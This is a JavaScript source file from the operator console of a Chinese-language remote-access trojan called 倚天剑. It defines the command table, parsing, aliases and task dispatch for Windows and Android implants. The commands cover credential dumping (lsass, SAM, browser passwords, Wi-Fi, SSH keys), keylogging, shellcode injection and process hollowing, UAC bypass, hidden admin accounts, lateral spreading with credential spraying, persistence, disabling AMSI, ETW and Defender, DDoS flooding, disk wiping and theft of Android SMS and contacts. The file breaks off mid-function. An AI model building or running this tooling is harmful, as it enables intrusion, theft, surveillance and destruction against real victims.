// 倚天剑控制台 · 命令表/分词/历史/补全/help/命令面板/常用操作条（自 console.js 拆分，1.1.1）
/* ============================================================ 命令表 ===
   这张表是控制台侧的「命令字典」，一处定义、四处复用：
     1. 命令名校验（原来是一个 60 项的平铺 Set，改一个名字要改两处）
     2. Ctrl+K 面板的分组渲染
     3. Tab 补全（命令名 + 参数名）
     4. help 的单条说明

   字段：
     n  命令名          g  分组      u  用法
     d  一句话说明      ex 示例      p  可补全的参数名
     b  位置参数映射（不给 key= 时按顺序吃裸参数）
     j  true 表示裸参数用空格拼起来（路径带空格时靠引号或直接拼）
   ============================================================ */
const WIN_CMD_SPEC = [
  // ---------------------------------------------------------- 侦察
  {n:"sysinfo", g:"recon", u:"sysinfo", d:"主机名/用户/系统/网卡/IP", ex:"sysinfo"},
  {n:"profile", g:"recon", u:"profile", d:"环境画像：权限/域/安全产品/VM/对抗建议", ex:"profile"},
  {n:"ps", g:"recon", u:"ps", d:"进程列表（PID/会话/内存/路径）", ex:"ps"},
  {n:"env", g:"recon", u:"env", d:"环境变量全量导出", ex:"env"},
  {n:"collect", g:"recon", u:"collect [scope=basic|all|creds]",
   d:"情报收集：软件/自启动/服务/USB/凭据线索", ex:"collect all", b:["scope"]},
  {n:"packinfo", g:"recon", u:"packinfo", d:"自身构建信息与 build_id", ex:"packinfo"},
  {n:"portscan", g:"recon", u:"portscan [host=<IP>] [ports=21,80,445] [timeout=]",
   d:"端口扫描，host 留空扫本机 /24", ex:"portscan host=10.0.0.5 ports=445,3389",
   p:["host","ports","timeout"], b:["host","ports"]},
  {n:"lan", g:"recon", u:"lan", d:"扫本机 /24 存活主机与开放端口", ex:"lan"},
  {n:"arp", g:"recon", u:"arp", d:"ARP 缓存表", ex:"arp"},
  {n:"netstat", g:"recon", u:"netstat", d:"TCP/UDP 连接与监听端口", ex:"netstat"},
  {n:"route", g:"recon", u:"route", d:"路由表", ex:"route"},
  {n:"grab", g:"recon", u:"grab patterns=<glob> [root=] [max_mb=50] [depth=6]",
   d:"按通配符批量打包成 zip 回传", ex:"grab patterns=*.docx;*.xlsx root=C:\\Users",
   p:["patterns","root","max_mb","depth"]},
  {n:"avscan", g:"recon", u:"avscan", d:"枚举已装杀软与实时防护状态", ex:"avscan"},

  // ---------------------------------------------------------- 文件
  {n:"ls", g:"file", u:"ls [path=<目录>]", d:"列目录", ex:"ls C:\\Users", b:["path"], j:true},
  {n:"pwd", g:"file", u:"pwd", d:"当前工作目录", ex:"pwd"},
  {n:"cd", g:"file", u:"cd <目录>", d:"切换工作目录", ex:"cd C:\\Windows\\Temp", b:["path"], j:true},
  {n:"cat", g:"file", u:"cat <文件>", d:"读文件内容", ex:"cat C:\\Windows\\win.ini", b:["path"], j:true},
  {n:"download", g:"file", u:"download <文件>", d:"把目标机文件拉回服务端 loot",
   ex:"download C:\\Users\\Public\\1.docx", b:["path"], j:true},
  {n:"upload", g:"file", u:"upload path=<目标路径> data_b64=<base64>",
   d:"上传文件（控制台文件页可直接拖）", ex:"upload path=C:\\1.txt data_b64=aGk=", b:["path","data_b64"]},
  {n:"rm", g:"file", u:"rm <路径>", d:"删除文件或目录", ex:"rm C:\\Windows\\Temp\\a.exe",
   b:["path"], j:true},
  {n:"mkdir", g:"file", u:"mkdir <目录>", d:"建目录", ex:"mkdir C:\\ProgramData\\Logs",
   b:["path"], j:true},
  {n:"screenshot", g:"file", u:"screenshot [screen=<序号>]", d:"截屏，返回 PNG", ex:"screenshot",
   p:["screen"]},

  // ---------------------------------------------------------- 执行
  {n:"shell", g:"exec", u:"shell <命令行>", d:"执行系统命令，输出流式回传",
   ex:"shell whoami /all", raw:true},
  {n:"cmd", g:"exec", u:"cmd <命令行>", d:"shell 的别名", ex:"cmd ipconfig /all", raw:true},
  {n:"psh", g:"exec", u:"psh script=\"<脚本>\" [timeout=]",
   d:"无文件 PowerShell（-EncodedCommand）", ex:"psh script=Get-Process | Select -First 5",
   p:["script","timeout"]},
  {n:"memexec", g:"exec", u:"memexec b64=<..>|path=<..> [args=] [run=true]",
   d:".NET 程序集直接加载进内存执行，不落盘", ex:"memexec path=C:\\1.exe",
   p:["b64","path","args","run"]},
  {n:"hollow", g:"exec", u:"hollow b64=|path= [host=] [args=] [wait=4000]",
   d:"进程镂空：完整 PE 塞进宿主进程", ex:"hollow path=C:\\1.exe host=svchost.exe",
   p:["b64","path","host","args","wait"]},
  {n:"scrun", g:"exec", u:"scrun sc=<base64> [wait=3000]", d:"在本进程内存里执行 shellcode",
   ex:"scrun sc=...", p:["sc","wait"]},
  {n:"inject", g:"exec", u:"inject pid=<PID> [dll=<路径>|sc=<b64>]",
   d:"跨进程注入 DLL 或 shellcode", ex:"inject pid=1234 dll=C:\\1.dll", p:["pid","dll","sc"]},
  {n:"apc", g:"exec", u:"apc pid=<PID> [dll=|sc=]", d:"APC 注入，不建远程线程",
   ex:"apc pid=1234 sc=...", p:["pid","dll","sc"]},
  {n:"ppid", g:"exec", u:"ppid [exe=<路径>] [parent=explorer.exe]",
   d:"父进程伪造，进程树里看不出是本马拉起", ex:"ppid exe=C:\\1.exe", p:["exe","parent"]},

  // ---------------------------------------------------------- 凭据
  {n:"lsassdump", g:"cred", u:"lsassdump [path=]", d:"comsvcs MiniDump 转储 lsass",
   ex:"lsassdump", p:["path"]},
  {n:"samdump", g:"cred", u:"samdump [dir=]", d:"reg save 三个 hive，出 NTLM 哈希",
   ex:"samdump", p:["dir"]},
  {n:"wdigest", g:"cred", u:"wdigest [action=on|off]", d:"打开 WDigest 明文缓存",
   ex:"wdigest on", p:["action"]},
  {n:"browserpass", g:"cred", u:"browserpass [browser=all|chrome|edge]",
   d:"浏览器保存的密码解密成明文", ex:"browserpass chrome", p:["browser"]},
  {n:"loot", g:"cred", u:"loot [what=all|session|cred|dpapi|rdp|firefox|thunderbird] [session=] [dest=] [show=true]",
   d:"后渗透打包：会话劫持 / 凭据管理器 / DPAPI 主密钥 / RDP 历史 / Firefox 与 Thunderbird 密码",
   ex:"loot what=cred", p:["what","session","dest","show"]},
  {n:"syscall", g:"evasion", u:"syscall [action=status|ssn|selftest|spoof] [name=]",
   d:"直接系统调用 + 调用栈伪造：看 ntdll hook、解 SSN、装配 syscall 桩",
   ex:"syscall action=status", p:["action","name"]},
  {n:"kernel", g:"evasion",
   u:"kernel action=status|host|load|unload|dev|ppl|cb|mods [svc=] [sys=] [path=] [ioctl=] [proc=] [wipe=0|1]",
   d:"内核层：注册成服务宿主、NtLoadDriver 装驱动、借 BYOVD 拿内核读写、查卸 lsass 的 PPL、看/摘内核回调。只有 C# 载荷有这层",
   ex:"kernel action=status", p:["action","svc","sys","path","ioctl","in","outlen","proc","wipe"]},
  {n:"browser", g:"cred", u:"browser", d:"浏览器历史/书签/Cookie 概况", ex:"browser"},
  {n:"wifi", g:"cred", u:"wifi", d:"本机保存的全部 WiFi 密码（明文）", ex:"wifi"},
  {n:"cmdkey", g:"cred", u:"cmdkey", d:"凭据管理器里的条目", ex:"cmdkey"},
  {n:"vpn", g:"cred", u:"vpn", d:"OpenVPN 配置 / auth-user-pass / 内联账号密码", ex:"vpn"},
  {n:"sshkeys", g:"cred", u:"sshkeys", d:"OpenSSH / PuTTY 私钥、config、known_hosts", ex:"sshkeys"},
  {n:"email", g:"cred", u:"email", d:"邮箱账号配置与密码库（Thunderbird/Outlook 线索）", ex:"email"},
  {n:"secrets", g:"cred", u:"secrets", d:"本地常见凭据文件（git/aws/docker/kube/FileZilla/PuTTY）", ex:"secrets"},
  {n:"credall", g:"cred", u:"credall", d:"一键汇总：OpenVPN + SSH + 邮箱 + 本地密钥文件", ex:"credall"},
  {n:"mailtest", g:"cred", u:"mailtest host=<smtp/imap> user=<账号> pass=<密码> [proto=imap|pop3|smtp]",
   d:"用采集到的邮箱账号密码验证登录", ex:"mailtest host=imap.example.com user=a@b.com pass=x",
   p:["host","user","pass","proto","port","ssl"], b:["host","user","pass"]},
  {n:"sshcheck", g:"cred", u:"sshcheck host=<主机> user=<用户> [key=<私钥>] [pass=<密码>]",
   d:"用采集到的 SSH 私钥/口令验证登录", ex:"sshcheck host=10.0.0.5 user=root key=/home/u/.ssh/id_rsa",
   p:["host","user","key","pass","port"], b:["host","user"]},
  {n:"keylog", g:"cred", u:"keylog [seconds=60] [path=]",
   d:"键盘记录，按窗口标题分段", ex:"keylog seconds=120", p:["seconds","path"]},
  {n:"clipmon", g:"cred", u:"clipmon [seconds=60] [path=]",
   d:"剪贴板监控，抓复制的密码/密钥", ex:"clipmon seconds=120", p:["seconds","path"]},

  // ---------------------------------------------------------- 提权
  {n:"stealtoken", g:"priv", u:"stealtoken [pid=] [cmd=]",
   d:"复制 SYSTEM 进程 token 起进程，一步到 SYSTEM", ex:"stealtoken cmd=cmd.exe",
   p:["pid","cmd"]},
  {n:"privs", g:"priv", u:"privs", d:"当前 token 的全部特权与状态", ex:"privs"},
  {n:"fodhelper", g:"priv", u:"fodhelper [action=add|del] [cmd=<路径>]",
   d:"fodhelper UAC 绕过，无弹窗拿高完整性", ex:"fodhelper add cmd=C:\\1.exe",
   p:["action","cmd"]},
  {n:"pebmask", g:"priv", u:"pebmask [cmd=] [path=]", d:"PEB 伪装：进程名/命令行显示为 svchost", ex:"pebmask"},
  {n:"memhide", g:"evasion", u:"memhide [action=all|unlink|relink|scrub|status]",
   d:"内存隐藏：从 LDR 三链摘除本模块 + 擦 PE 头非关键区",
   ex:"memhide action=status", p:["action"]},
  {n:"adduser", g:"priv", u:"adduser user=<名> pass=<密码> [hide=true]",
   d:"建管理员账户并从登录界面隐藏", ex:"adduser user=svc$ pass=P@ssw0rd",
   p:["user","pass","hide"], b:["user","pass"]},
  {n:"rmusr", g:"priv", u:"rmusr user=<名>", d:"删账户 + 清隐藏项", ex:"rmusr user=svc$",
   p:["user"], b:["user"]},
  {n:"rdp", g:"priv", u:"rdp [action=on|off]", d:"开远程桌面 + 关 NLA + 放行防火墙",
   ex:"rdp on", p:["action"]},

  // ---------------------------------------------------------- 横向
  {n:"spread", g:"lateral", u:"spread mode=lan|usb|smb|auto [cidr=] [creds=] [method=]",
   d:"横向扩散：LAN 扫描 / U 盘监控 / SMB 凭据复用 / 自动凭据喷洒", ex:"spread auto creds=Administrator:P@ss",
   p:["mode","cidr","host","user","pass","creds","creds_file","method","max_hosts","max_creds"],
   b:["mode"]},
  {n:"lateral", g:"lateral", u:"lateral [hosts=IP,...] [creds=user:pass;...] [method=auto|schtasks|sc|wmi]",
   d:"445 探测 + 凭据喷洒 + SMB 投放（C# 自动横向）", ex:"lateral creds=Administrator:P@ss",
   p:["hosts","creds","creds_file","method","max_hosts","max_creds","current"]},
  {n:"smb", g:"lateral", u:"smb host=<IP> user=<用户> pass=<密码>",
   d:"凭据复用 + schtasks/sc/wmi 远程落地", ex:"smb host=10.0.0.5 user=admin pass=P@ss",
   p:["host","user","pass","method"], b:["host","user","pass"]},
  {n:"usb", g:"lateral", u:"usb poll=<秒>", d:"U 盘插入监控，自动投放副本", ex:"usb poll=5",
   p:["poll"]},
  {n:"socks_open", g:"lateral", u:"socks_open", d:"开一条转发流（跳板页会自动调用）",
   ex:"socks_open"},

  // ---------------------------------------------------------- 持久化
  {n:"persist", g:"persist", u:"persist [method=auto|run|run_hklm|startup|schtask|service]",
   d:"安装持久化，auto = 三条冗余同时上", ex:"persist auto", p:["method"], b:["method"]},
  {n:"evtpersist", g:"persist", u:"evtpersist [action=add|del|list] [trigger=] [name=]",
   d:"触发式持久化：事件型等系统出事才拉起，时间型兜底保活",
   ex:"evtpersist add trigger=minute", p:["action","trigger","name"], b:["action"]},
  {n:"unpersist", g:"persist", u:"unpersist", d:"清除全部持久化痕迹", ex:"unpersist"},
  {n:"hide", g:"persist", u:"hide [dir=<目录>]", d:"迁移到隐藏目录 + 隐藏属性 + 重装持久化",
   ex:"hide", p:["dir"], b:["dir"]},
  {n:"sticky", g:"persist", u:"sticky [action=add|del]", d:"IFEO 粘滞键后门", ex:"sticky add",
   p:["action"]},
  {n:"wmipersist", g:"persist", u:"wmipersist [action=add|del] [name=] [cmd=]",
   d:"WMI 永久事件订阅", ex:"wmipersist add", p:["action","name","cmd"]},
  {n:"asetup", g:"persist", u:"asetup [action=add|del] [guid=] [cmd=]",
   d:"Active Setup，每次登录触发", ex:"asetup add", p:["action","guid","cmd"]},
  {n:"comhijack", g:"persist", u:"comhijack [action=add|del] [clsid=] [dll=]",
   d:"HKCU 下伪造 COM 类劫持组件加载", ex:"comhijack add", p:["action","clsid","dll"]},

  // ---------------------------------------------------------- 对抗
  {n:"evasion", g:"evasion", u:"evasion", d:"对抗总览：当前已生效的对抗项", ex:"evasion"},
  {n:"amsi", g:"evasion", u:"amsi", d:"AMSI 进程内补丁", ex:"amsi"},
  {n:"unhook", g:"evasion", u:"unhook", d:"ntdll 用户态钩子还原", ex:"unhook"},
  {n:"blockdlls", g:"evasion", u:"blockdlls", d:"禁止非微软签名 DLL 注入子进程", ex:"blockdlls"},
  {n:"antidump", g:"evasion", u:"antidump", d:"反内存转储：镜像头清零", ex:"antidump"},
  {n:"mask", g:"evasion", u:"mask [seconds=60]", d:"静默休眠，期间敏感密钥加密驻留",
   ex:"mask seconds=120", p:["seconds"]},
  {n:"hv", g:"evasion", u:"hv", d:"虚拟化综合判定（只读）", ex:"hv"},
  {n:"hwbp", g:"evasion", u:"hwbp", d:"硬件断点检测 DR0~DR3", ex:"hwbp"},
  {n:"windbg", g:"evasion", u:"windbg", d:"调试器窗口类名枚举", ex:"windbg"},
  {n:"vs", g:"evasion", u:"vs", d:"虚拟化设备与驱动服务明细", ex:"vs"},
  {n:"etwall", g:"evasion", u:"etwall", d:"ETW 全面压制", ex:"etwall"},
  {n:"pslog", g:"evasion", u:"pslog", d:"关闭 PowerShell 三类日志", ex:"pslog"},
  {n:"amsiprov", g:"evasion", u:"amsiprov", d:"注销 AMSI Provider", ex:"amsiprov"},
  {n:"selfdel", g:"evasion", u:"selfdel", d:"自删除：起 cmd 延时删自身", ex:"selfdel"},
  {n:"masq", g:"evasion", u:"masq", d:"伪装副本 + 时间戳对齐", ex:"masq"},
  {n:"fw", g:"evasion", u:"fw", d:"防火墙规则层对抗（只读体检/放行）", ex:"fw"},

  // ---------------------------------------------------------- 干扰
  {n:"msgbox", g:"misc", u:"msgbox text=<内容>", d:"弹消息框", ex:"msgbox text=系统需要重启",
   b:["text"], j:true},
  {n:"open", g:"misc", u:"open url=<地址>", d:"用默认浏览器打开网址", ex:"open url=http://a.com",
   b:["url"]},
  {n:"wallpaper", g:"misc", u:"wallpaper path=<图片>", d:"换壁纸", ex:"wallpaper path=C:\\1.jpg",
   b:["path"], j:true},
  {n:"defender", g:"misc", u:"defender [action=on|off]", d:"Defender 实时保护开关",
   ex:"defender off", p:["action"]},
  {n:"exclude", g:"misc", u:"exclude [path=]", d:"把路径加进 Defender 排除项", ex:"exclude",
   p:["path"]},
  {n:"firewall", g:"misc", u:"firewall [action=on|off]", d:"防火墙开关", ex:"firewall off",
   p:["action"]},
  {n:"av", g:"misc", u:"av", d:"杀软列表", ex:"av"},
  {n:"avkill", g:"misc", u:"avkill [name=]", d:"结束杀软进程", ex:"avkill", p:["name"]},
  {n:"defenderkill", g:"misc", u:"defenderkill", d:"强停 Defender 服务", ex:"defenderkill"},

  // ---------------------------------------------------------- 压测 / 破坏
  {n:"flood", g:"stress", u:"flood kind=<udp|syn|tls|conn|http|slow> host= port= [threads=8] [sec=60]",
   d:"压测（控制台有可视化面板，可全机群发）", ex:"flood kind=udp host=1.2.3.4 port=80",
   p:["kind","host","port","threads","sec","pps","size","spoof","hold","path","post"]},
  {n:"wipe", g:"stress", u:"wipe mode=<probe|fast|mbr|vss|bcd|files|all> token=<令牌>",
   d:"不可逆破坏性载荷，令牌不符直接拒绝", ex:"wipe mode=probe",
   p:["mode","token"]},

  // ---------------------------------------------------------- 其它
  {n:"sleep", g:"sys", u:"sleep [sleep=<秒>] [jitter=<0-99>]", d:"查看/调整心跳间隔",
   ex:"sleep 30 40", p:["sleep","jitter"]},
  {n:"help", g:"sys", u:"help [命令名]", d:"命令参考；给命令名只看那一条", ex:"help persist",
   b:["topic"]},
  {n:"packs", g:"sys", u:"packs", d:"列出可加载的能力包", ex:"packs"},
  {n:"extend", g:"sys", u:"extend action=list|load|unload name=<包名>",
   d:"运行时加载/卸载能力包，不落盘", ex:"extend action=list", p:["action","name"]},
  {n:"regread", g:"sys", u:"regread key=<路径> [name=<值名>]", d:"读注册表",
   ex:"regread key=HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion name=ProgramFilesDir",
   p:["key","name"], b:["key","name"]},
  {n:"regwrite", g:"sys", u:"regwrite key=<路径> [name=<值名>] value=<值>", d:"写注册表",
   ex:"regwrite key=HKCU\\Software\\X name=a value=b", p:["key","name","value"],
   b:["key","name","value"]},
  {n:"regdel", g:"sys", u:"regdel key=<路径> [name=<值名>]", d:"删注册表键或值",
   ex:"regdel key=HKCU\\Software\\X name=a", p:["key","name"], b:["key","name"]},
  {n:"kill", g:"sys", u:"kill", d:"断开并退出（保留持久化）", ex:"kill"},
  {n:"selfdestruct", g:"sys", u:"selfdestruct", d:"自毁：拆驻留 + 清痕迹 + 删自身",
   ex:"selfdestruct"},
];

/* Android 载荷命令表：按 Agent.java dispatch 的实际能力编写，不用 Windows 示例。
   路径是 Android 风格（/sdcard、/storage/emulated/0），没有 psh / 注册表 / 注入 /
   内核 / 凭据转储这些 Windows 能力。命令白名单由服务端 _v2_caps_for 同步约束。 */
const ANDROID_CMD_SPEC = [
  // 侦察 / 情报
  {n:"sysinfo", g:"recon", u:"sysinfo", d:"设备画像：型号/系统/架构/网络/存储（同 collect basic）",
   ex:"sysinfo"},
  {n:"collect", g:"recon", u:"collect [scope=basic|apps|net|all]",
   d:"Android 情报：设备指纹 / 应用列表 / 网络接口与路由 / 存储", ex:"collect scope=apps",
   p:["scope"], b:["scope"], enums:{scope:["basic","apps","net","all"]}},

  // 移动端数据
  {n:"sms", g:"mobile", u:"sms [limit=200]", d:"读取短信（需 READ_SMS 授权）",
   ex:"sms limit=50", p:["limit"], b:["limit"]},
  {n:"contacts", g:"mobile", u:"contacts [limit=500]", d:"读取联系人（需 READ_CONTACTS 授权）",
   ex:"contacts limit=100", p:["limit"], b:["limit"]},
  {n:"calllog", g:"mobile", u:"calllog [limit=200]", d:"读取通话记录（需 READ_CALL_LOG 授权）",
   ex:"calllog limit=50", p:["limit"], b:["limit"]},
  {n:"screenshot", g:"mobile", u:"screenshot", d:"尝试 screencap；普通应用无权限时会返回说明",
   ex:"screenshot"},
  {n:"openurl", g:"mobile", u:"openurl url=<URL>", d:"用系统浏览器打开 URL",
   ex:"openurl url=https://example.com", p:["url"], b:["url"]},
  {n:"toast", g:"mobile", u:"toast text=<文本>", d:"弹一条系统 Toast",
   ex:"toast text=hello", p:["text"], b:["text"], j:true},

  // 文件
  {n:"pwd", g:"file", u:"pwd", d:"当前工作目录（默认 /sdcard）", ex:"pwd"},
  {n:"ls", g:"file", u:"ls [path=<目录>]", d:"列目录", ex:"ls /sdcard/Download",
   b:["path"], j:true},
  {n:"cd", g:"file", u:"cd <目录>", d:"切换工作目录", ex:"cd /sdcard/DCIM",
   b:["path"], j:true},
  {n:"cat", g:"file", u:"cat <文件>", d:"读文本文件", ex:"cat /sdcard/Download/a.txt",
   b:["path"], j:true},
  {n:"mkdir", g:"file", u:"mkdir <目录>", d:"创建目录", ex:"mkdir /sdcard/yj",
   b:["path"], j:true},
  {n:"rm", g:"file", u:"rm <路径>", d:"删除文件或目录", ex:"rm /sdcard/yj/a.txt",
   b:["path"], j:true},
  {n:"download", g:"file", u:"download <文件路径>", d:"读取文件原始字节并作为二进制结果回传",
   ex:"download /sdcard/Download/a.txt", b:["path"], j:true},
  {n:"grab", g:"file", u:"grab path=<文件或目录>", d:"单文件直接回传，目录递归打包成 zip 回传",
   ex:"grab path=/sdcard/Download", p:["path"], b:["path"], j:true},
  {n:"upload", g:"file", u:"upload path=<目标路径> data_b64=<base64>",
   d:"写入文件；控制台「文件」页 Drag&Drop 会自动编码", ex:"upload path=/sdcard/yj/a.txt data_b64=aGk=",
   p:["path","data_b64"], b:["path","data_b64"]},

  // 执行
  {n:"shell", g:"exec", u:"shell <命令>", d:"/system/bin/sh 执行（toybox，普通应用 uid）",
   ex:"shell getprop ro.product.model", raw:true},

  // 持久化 / 控制
  {n:"persist", g:"persist", u:"persist", d:"设置 AlarmManager 定时唤醒（15 分钟）并拉起前台服务",
   ex:"persist"},
  {n:"sleep", g:"sys", u:"sleep [sleep=<秒>] [jitter=<0-90>]", d:"查看/调整轮询间隔",
   ex:"sleep 30 10", p:["sleep","jitter"]},
  {n:"kill", g:"sys", u:"kill", d:"退出进程（保留已设置的持久化）", ex:"kill"},
  {n:"selfdestruct", g:"sys", u:"selfdestruct", d:"清除自身痕迹并退出", ex:"selfdestruct"},
  {n:"help", g:"sys", u:"help [命令名]", d:"命令参考", ex:"help collect", b:["topic"]},
];

const GROUP_NAMES = {
  recon:  "侦察 · 先看清环境",
  file:   "文件 · 上下行与增删",
  exec:   "执行 · 命令与内存加载",
  cred:   "凭据 · 抓密码",
  priv:   "提权 · 拿到更高完整性",
  lateral:"横向 · 往别的机器去",
  persist:"持久化 · 断线也能回来",
  evasion:"对抗 · 少留痕迹",
  misc:   "干扰 · 关防护与演示",
  stress: "压测 · 与破坏性载荷",
  sys:    "系统 · 会话与注册表",
  mobile: "移动端 · 短信/联系人/设备",
};

let CMD_SPEC = WIN_CMD_SPEC;
const CMD_BY_NAME = {};
const KNOWN = new Set();
function applyCmdSpec(spec) {
  CMD_SPEC = spec;
  Object.keys(CMD_BY_NAME).forEach(k => { delete CMD_BY_NAME[k]; });
  KNOWN.clear();
  CMD_SPEC.forEach(c => { CMD_BY_NAME[c.n] = c; KNOWN.add(c.n); });
}
applyCmdSpec(WIN_CMD_SPEC);

/* 别名。只收「手会自然敲出来」的写法，不收造出来的缩写。
   clear / cls / history / ? 是控制台本地命令，不进这张表（见 runCmd）。 */
const ALIAS = {
  ll: "ls", dir: "ls", lsdir: "ls",
  type: "cat", more: "cat",
  get: "download", put: "upload",
  del: "rm", remove: "rm", md: "mkdir",
  exec: "shell", run: "shell", sh: "shell", s: "shell",
  info: "sysinfo", sys: "sysinfo",
  sc: "screenshot",
  pass: "browserpass", pwdump: "browserpass",
  ps1: "psh",
  exit: "kill", quit: "kill",
  lsass: "lsassdump", hashdump: "samdump",
  re: "regread", rw: "regwrite", rd: "regdel",
  token: "stealtoken", steal: "stealtoken",
  uac: "fodhelper",
};

/* 控制台自己消化的命令：不发往目标机。 */
const LOCAL_CMDS = {
  clear: "清屏", cls: "清屏",
  history: "看命令历史", hist: "看命令历史",
  "?": "等于 help",
};

/* 参数补全的候选值：只给枚举型参数，自由文本给了也是噪音。 */
const ENUM_VALS = {
  method: ["auto","run","run_hklm","startup","schtask","service"],
  mode: ["lan","usb","smb","probe","fast","mbr","vss","bcd","files","all"],
  action: ["add","del","list","on","off","load","unload",
           "all","unlink","relink","scrub","status",
           "ssn","selftest","spoof"],
  scope: ["basic","all","creds","apps","net"],
  trigger: ["process","logon","boot","power","net","usb","rdp","timesync","crash",
            "minute","hourly","daily","all"],
  browser: ["all","chrome","edge","firefox"],
  what: ["all","session","cred","dpapi","rdp","firefox"],
  kind: ["udp","syn","tls","conn","http","slow"],
  screen: ["0","1","2"],
};

/* --------------------------------------------------------- 分词 ---------
   原来的实现直接 split(/\s+/)，带空格的路径会被切成两段，
   `ls C:\Program Files` 只会拿到 C:\Program。
   这里按 shell 的规矩来：双引号、单引号内的空格不切，引号本身吃掉。
   反斜杠不当转义符——Windows 路径里全是反斜杠，当转义符等于自毁。
   ---------------------------------------------------------------------- */
function tokenize(line) {
  const out = [];
  let cur = "", quote = null, has = false;
  for (let i = 0; i < line.length; i++) {
    const ch = line[i];
    if (quote) {
      if (ch === quote) quote = null;
      else cur += ch;
    } else if (ch === '"' || ch === "'") {
      quote = ch; has = true;
    } else if (/\s/.test(ch)) {
      if (cur.length || has) { out.push(cur); cur = ""; has = false; }
    } else {
      cur += ch;
    }
  }
  if (cur.length || has) out.push(cur);
  return out;
}

/* 命令名后面那段原文，去掉首尾空白。
   shell 要走原文：引号、管道、重定向都得原样交给目标机的 cmd.exe，
   先分词再拼回去会破坏 `"a b"` 这种边界。 */
function rawTail(line) {
  const m = line.match(/^\s*\S+\s*/);
  return m ? line.slice(m[0].length) : "";
}

function parseArgs(tokens) {
  const kv = {}, bare = [];
  for (const t of tokens) {
    const i = t.indexOf("=");
    if (i > 0) kv[t.slice(0, i)] = t.slice(i + 1);
    else bare.push(t);
  }
  return {kv: kv, bare: bare};
}

/* 把位置参数按 spec.b 的名单塞进 kv。 */
function bindBare(cmd, kv, bare) {
  const sp = CMD_BY_NAME[cmd];
  if (!sp || !sp.b) return;
  const vals = sp.j ? [bare.join(" ")] : bare;
  sp.b.forEach((k, i) => {
    if (kv[k] === undefined && vals[i] !== undefined && vals[i] !== "") kv[k] = vals[i];
  });
}

async function runCmd() {
  if (!S.cur) { term('<span class="err">先选择一个会话</span>'); return; }
  const line = $("cmd").value.trim();
  if (!line) return;
  $("cmd").value = "";
  hideTabHint();
  pushHist(line);
  term('<span class="cmd">$ ' + esc(line) + "</span>");

  let cmd = tokenize(line)[0] || "";
  // 控制台自己处理的几条，不下发到植入体
  if (cmd === "clear" || cmd === "cls") { termEmpty(); return; }
  if (cmd === "history" || cmd === "hist") { showHist(); return; }
  if (cmd === "?") cmd = "help";

  // 别名：换掉命令名，原文尾部一字不动
  const alias = ALIAS[cmd];
  if (alias) {
    if (!KNOWN.has(alias)) {
      term('<span class="err">当前平台不支持 ' + esc(cmd) + " → " + esc(alias) + "</span>");
      return;
    }
    const tail = rawTail(line);
    const rewritten = alias + (tail ? " " + tail : "");
    term('<span class="sys">→ ' + esc(rewritten) + "</span>");
    return runCmdLine(rewritten);
  }
  return runCmdLine(line);
}

async function runCmdLine(line) {
  if (!S.cur) { term('<span class="err">先选择一个会话</span>'); return; }
  let cmd = tokenize(line)[0] || "";
  if (cmd === "cmd") cmd = "shell";
  if (!KNOWN.has(cmd)) {
    const near = nearest(cmd);
    term('<span class="err">没有这条命令: ' + esc(cmd) + "</span>" +
         (near ? ' <span class="sys">是不是 ' + esc(near) + "？</span>" : "") +
         '<span class="sys">  Ctrl+K 看全部命令</span>');
    return;
  }

  // help 在本地渲染：不占一次往返，翻命令时不用等心跳
  if (cmd === "help") {
    renderHelp(tokenize(line).slice(1).join(" "));
    return;
  }

  const sp = CMD_BY_NAME[cmd];
  const tail = rawTail(line);
  const tokens = tokenize(tail);
  let args = {};
  if (sp.raw) {
    // shell / cmd：整段原文交给目标机，引号管道重定向都不动
    args = {cmd: tail};
  } else if (cmd === "sleep") {
    // 老写法 `sleep 30 40` 是裸的两个数字，优先按位置解
    if (tokens.length && tokens[0].indexOf("=") < 0) {
      args = {sleep: parseInt(tokens[0] || "5"), jitter: parseInt(tokens[1] || "20")};
    } else {
      const p = parseArgs(tokens);
      args = p.kv;
      bindBare(cmd, args, p.bare);
    }
  } else {
    const p = parseArgs(tokens);
    args = p.kv;
    bindBare(cmd, args, p.bare);
  }
  try {
    const j = await api("/api/task", {method: "POST",
      body: {session: S.cur, cmd: cmd, args: args}});
    pollTask(j.task_id, cmd);
  } catch (e) {
    term('<span class="err">' + esc(e.message) + "</span>");
  }
}

/* 敲错命令时给一个最近的候选。编辑距离 <= 2 才提示。 */
function nearest(word) {
  let best = null, bd = 99;
  const cands = Object.keys(CMD_BY_NAME).concat(Object.keys(ALIAS));
  for (const c of cands) {
    const d = lev(word, c);
    if (d < bd) { bd = d; best = c; }
  }
  return bd <= 2 ? best : null;
}
function lev(a, b) {
  const m = a.length, n = b.length;
  if (!m) return n;
  if (!n) return m;
  let prev = new Array(n + 1);
  for (let j = 0; j <= n; j++) prev[j] = j;
  for (let i = 1; i <= m; i++) {
    const cur = [i];
    for (let j = 1; j <= n; j++) {
      cur[j] = Math.min(prev[j] + 1, cur[j - 1] + 1,
                        prev[j - 1] + (a[i - 1] === b[j - 1] ? 0 : 1));
    }
    prev = cur;
  }
  return prev[n];
}

/* ------------------------------------------------------- 历史 ---------- */
const HIST_KEY = "yj_hist";
function loadHist() {
  try { return JSON.parse(localStorage.getItem(HIST_KEY) || "[]") || []; }
  catch (e) { return []; }
}
function pushHist(line) {
  const h = loadHist();
  if (h[h.length - 1] === line) { S.hi = h.length; return; }
  h.push(line);
  // 只留最近 300 条，再长翻起来没意义
  while (h.length > 300) h.shift();
  try { localStorage.setItem(HIST_KEY, JSON.stringify(h)); } catch (e) {}
  S.hi = h.length;
}
function showHist() {
  const h = loadHist();
  if (!h.length) { term('<span class="sys">还没有历史</span>'); return; }
  const rows = h.slice(-40).map((x, i) =>
    '<div><span class="sys">' + (h.length - Math.min(40, h.length) + i + 1) +
    "</span>  " + esc(x) + "</div>").join("");
  term('<div class="sys">最近 ' + Math.min(40, h.length) + " 条（↑ 直接取）</div>" + rows);
}

/* ------------------------------------------------------- 补全 ---------- */
let _tabState = {prefix: "", list: [], idx: -1, start: 0};
function hideTabHint() {
  const el = $("tabhint");
  el.classList.remove("on");
  el.innerHTML = "";
  _tabState = {prefix: "", list: [], idx: -1, start: 0};
}
function complete() {
  const inp = $("cmd");
  const val = inp.value;
  const caret = inp.selectionStart == null ? val.length : inp.selectionStart;
  const left = val.slice(0, caret);

  // 正在补的是第几段
  const m = left.match(/(\S*)$/);
  const word = m ? m[1] : "";
  const wordStart = caret - word.length;
  const before = left.slice(0, wordStart).trim();
  const isFirst = before.length === 0;

  let pool = [];
  if (isFirst) {
